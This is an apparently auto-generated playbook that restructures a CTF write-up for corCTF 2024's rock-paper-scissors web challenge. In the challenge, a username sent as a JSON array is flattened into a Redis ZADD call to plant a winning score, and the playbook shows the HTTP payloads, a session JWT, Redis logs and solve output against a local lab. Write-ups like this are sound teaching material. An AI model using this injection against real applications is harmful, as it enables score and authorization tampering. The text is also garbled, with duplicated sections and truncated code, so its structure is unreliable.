# rock-paper-scissors

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-967E4CADB424BE3D`
> Repository: siunam321/CTF-Writeups
> Original path: corCTF-2024/web/rock-paper-scissors/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2024/web/rock-paper-scissors/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** corCTF 2024
**Difficulty:** 

## Description

79 solves / 138 points Author: @larry Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

79 solves / 138 points Author: @larry Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for rock-paper-scissors and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- After the CTF Ended
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: Upon visiting, we're met with a prompt, which requires us to submit our username: Burp Suite HTTP history: After submitting our username, it'll send a POST request to /new, with a JSON body data. Then, the server respond us with a new cookie called session. In the session cookie's value, it starts with ey, which is base64 encoded character { (I knew this from experience). Also, it has 3 parts and the delimiter is .. That being said, the session cookie is a JWT (JSON Web Token). Now,

```bash
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|18:26:06(HKT)]
└> file rock-paper-scissors.tar.gz
rock-paper-scissors.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 81920
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|18:26:09(HKT)]
└> tar xvzf rock-paper-scissors.tar.gz
rock-paper-scissors/
rock-paper-scissors/docker-compose.yml
rock-paper-scissors/index.js
rock-paper-scissors/package-lock.json
rock-paper-scissors/package.json
rock-paper-scissors/static/
rock-paper-scissors/static/main.js
rock-paper-scissors/static/scoreboard.html
rock-paper-scissors/static/scoreboard.js
rock-paper-scissors/static/index.html
rock-paper-scissors/Dockerfile
```

**Expected:** import Redis from 'ioredis';
import fastify from 'fastify';
[...]
import fastifyJwt from '@fastify/jwt';
[...]
const redis = new Redis(6379, "redis");
const app = fastify();
[...]
app.register(fastifyJwt, { secret: <REDACTED_SECRET> || randomBytes(32), cookie: { cookieName: 'session' } });

app.register(fastifyCookie);

await redis.zadd('scoreboard', 1336, 'FizzBuzz101');
[...]
app.get('/flag', async (req, res) => {
    try {
        await req.jwtVerify();
    } catch(e) {
        return res.status(400).send({ error: 'invalid token' });
    }
    const score = await redis.zscore('scoreboard', req.user.username);
    if (score && score > 1336) {
        return res.send(process.env.FLAG || '<REDACTED_FLAG>');
    }
    return res.send('You gotta beat Fizz!');
})
...
import { randomBytes, randomInt } from 'node:crypto';
[...]
const winning = new Map([
    ['🪨', '📃'],
    ['📃', '✂️'],
    ['✂️', '🪨']
]);
[...]
app.post('/play', async (req, res) => {
    try {
        await req.jwtVerify();
    } catch(e) {
        return res.status(400).send({ error: 'invalid token' });
    }
    const { game, username } = req.user;
    const { position } = req.body;
    const system = ['🪨', '📃'

### enumeration: Enumeration (command 2)

Index page: Upon visiting, we're met with a prompt, which requires us to submit our username: Burp Suite HTTP history: After submitting our username, it'll send a POST request to /new, with a JSON body data. Then, the server respond us with a new cookie called session. In the session cookie's value, it starts with ey, which is base64 encoded character { (I knew this from experience). Also, it has 3 parts and the delimiter is .. That being said, the session cookie is a JWT (JSON Web Token). Now,

```javascript
app.post('/new', async (req, res) => {
    const { username } = req.body;
    const game = randomBytes(8).toString('hex');
    await redis.set(game, 0);
    return res.setCookie('session', await res.jwtSign({ username, game })).send('OK');
});
```

**Expected:** import Redis from 'ioredis';
import fastify from 'fastify';
[...]
import fastifyJwt from '@fastify/jwt';
[...]
const redis = new Redis(6379, "redis");
const app = fastify();
[...]
app.register(fastifyJwt, { secret: <REDACTED_SECRET> || randomBytes(32), cookie: { cookieName: 'session' } });

app.register(fastifyCookie);

await redis.zadd('scoreboard', 1336, 'FizzBuzz101');
[...]
app.get('/flag', async (req, res) => {
    try {
        await req.jwtVerify();
    } catch(e) {
        return res.status(400).send({ error: 'invalid token' });
    }
    const score = await redis.zscore('scoreboard', req.user.username);
    if (score && score > 1336) {
        return res.send(process.env.FLAG || '<REDACTED_FLAG>');
    }
    return res.send('You gotta beat Fizz!');
})
...
import { randomBytes, randomInt } from 'node:crypto';
[...]
const winning = new Map([
    ['🪨', '📃'],
    ['📃', '✂️'],
    ['✂️', '🪨']
]);
[...]
app.post('/play', async (req, res) => {
    try {
        await req.jwtVerify();
    } catch(e) {
        return res.status(400).send({ error: 'invalid token' });
    }
    const { game, username } = req.user;
    const { position } = req.body;
    const system = ['🪨', '📃'

### analysis: After the CTF Ended

After reading some writeups when the CTF ended, I learned that we can parse our username as an array into the zadd method! If we Google "ioredis zadd", there's a result of this GitHub Issue: After reading a little bit, this comment brought my attention: [...]Since ioredis flattens arguments, the following form is supported: javascript redis.zadd('key', [17, 'a'], [18, 'b'], [19, 'c']) Huh? Wait it supports multiple scores?? If we look at the Redis official documentation about command ZADD (I was

**Expected:** ZADD key [NX | XX] [GT | LT] [CH] [INCR] score member [score member...]
...
ZADD key score member [score member...]
...
ZADD scoreboard 123 "dummy_username" 1337 "flag_username"

### exploitation: Exploitation

To test this, we can build the Docker images and run the containers locally: Now, to check the Redis logs in real-time, we can go to our Redis container and use command MONITOR: Then, we can go to localhost:8080 and test it! First, we'll need to let the application to sign our JWT with the following payload and get the session cookie: Then, use the new session cookie to lose once in the game at POST route /play: In our Redis log, we should see this: As you can see, the ZADD command sets score 0

```bash
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors/rock-paper-scissors)-[2024.07.29|19:41:55(HKT)]
└> docker container list
CONTAINER ID   IMAGE                       COMMAND                  CREATED              STATUS              PORTS                                         NAMES
5dc55349c71a   rock-paper-scissors-chall   "docker-entrypoint.s…"   About a minute ago   Up About a minute   0.0.0.0:8080->8080/tcp, :::8080->8080/tcp     rock-paper-scissors-chall-1
3efdf78fc5dc   redis                       "docker-entrypoint.s…"   About a minute ago   Up About a minute   0.0.0.0:32769->6379/tcp, :::32769->6379/tcp   rock-paper-scissors-redis-1
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors/rock-paper-scissors)-[2024.07.29|19:42:17(HKT)]
└> docker exec -it 3efdf78fc5dc /bin/bash
root@3efdf78fc5dc:/data# redis-cli monitor
OK
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|19:36:31(HKT)]
└> cd rock-paper-scissors   
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors/rock-paper-scissors)-[2024.07.29|19:36:33(HKT)]
└> docker compose -f "docker-compose.yml" up -d --build
[...]
...
1722253842.766544 [0 {target_ip}:45722] "zadd" "scoreboard" "0" "dummy_username" "1337" "flag_username"
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|20:08:48(HKT)]
└> python3 solve.py
[*] Creating new username with body data: {'username': ['dummy_username', 1337, 'flag_username']}
[*] Losing the game intentionally...
[*] Creating new username with body data: {'username': 'flag_username'}
[*] Getting the flag...
[+] We got the flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

To test this, we can build the Docker images and run the containers locally: Now, to check the Redis logs in real-time, we can go to our Redis container and use command MONITOR: Then, we can go to localhost:8080 and test it! First, we'll need to let the application to sign our JWT with the following payload and get the session cookie: Then, use the new session cookie to lose once in the game at POST route /play: In our Redis log, we should see this: As you can see, the ZADD command sets score 0

Documented artifact:
POST /new HTTP/1.1
Host: localhost:8080
Content-Type: application/json
Content-Length: 52

{
  "username": [
    "dummy_username",
    1337,
    "flag_username"
  ]
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|19:36:31(HKT)]
└> cd rock-paper-scissors   
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors/rock-paper-scissors)-[2024.07.29|19:36:33(HKT)]
└> docker compose -f "docker-compose.yml" up -d --build
[...]
...
1722253842.766544 [0 {target_ip}:45722] "zadd" "scoreboard" "0" "dummy_username" "1337" "flag_username"
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|20:08:48(HKT)]
└> python3 solve.py
[*] Creating new username with body data: {'username': ['dummy_username', 1337, 'flag_username']}
[*] Losing the game intentionally...
[*] Creating new username with body data: {'username': 'flag_username'}
[*] Getting the flag...
[+] We got the flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 3)

To test this, we can build the Docker images and run the containers locally: Now, to check the Redis logs in real-time, we can go to our Redis container and use command MONITOR: Then, we can go to localhost:8080 and test it! First, we'll need to let the application to sign our JWT with the following payload and get the session cookie: Then, use the new session cookie to lose once in the game at POST route /play: In our Redis log, we should see this: As you can see, the ZADD command sets score 0

Documented artifact:
POST /play HTTP/1.1
Host: localhost:8080
Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6WyJkdW1teV91c2VybmFtZSIsMTMzNywiZmxhZ191c2VybmFtZSJdLCJnYW1lIjoiYzMxNWFiMzQ1MDVlMjA4ZiIsImlhdCI6MTcyMjI1MzY4N30.Y9hb-dnr-jPv7xU7LiUcd-WPWq3PTxXBjBzsFondsdc
Content-Type: application/json
Content-Length: 15

{
  "position": ""
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|19:36:31(HKT)]
└> cd rock-paper-scissors   
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors/rock-paper-scissors)-[2024.07.29|19:36:33(HKT)]
└> docker compose -f "docker-compose.yml" up -d --build
[...]
...
1722253842.766544 [0 {target_ip}:45722] "zadd" "scoreboard" "0" "dummy_username" "1337" "flag_username"
...
┌[siunam♥Mercury]-(~/ctf/corCTF-2024/web/rock-paper-scissors)-[2024.07.29|20:08:48(HKT)]
└> python3 solve.py
[*] Creating new username with body data: {'username': ['dummy_username', 1337, 'flag_username']}
[*] Losing the game intentionally...
[*] Creating new username with body data: {'username': 'flag_username'}
[*] Getting the flag...
[+] We got the flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `corCTF-2024/web/rock-paper-scissors/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/corCTF-2024/web/rock-paper-scissors/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
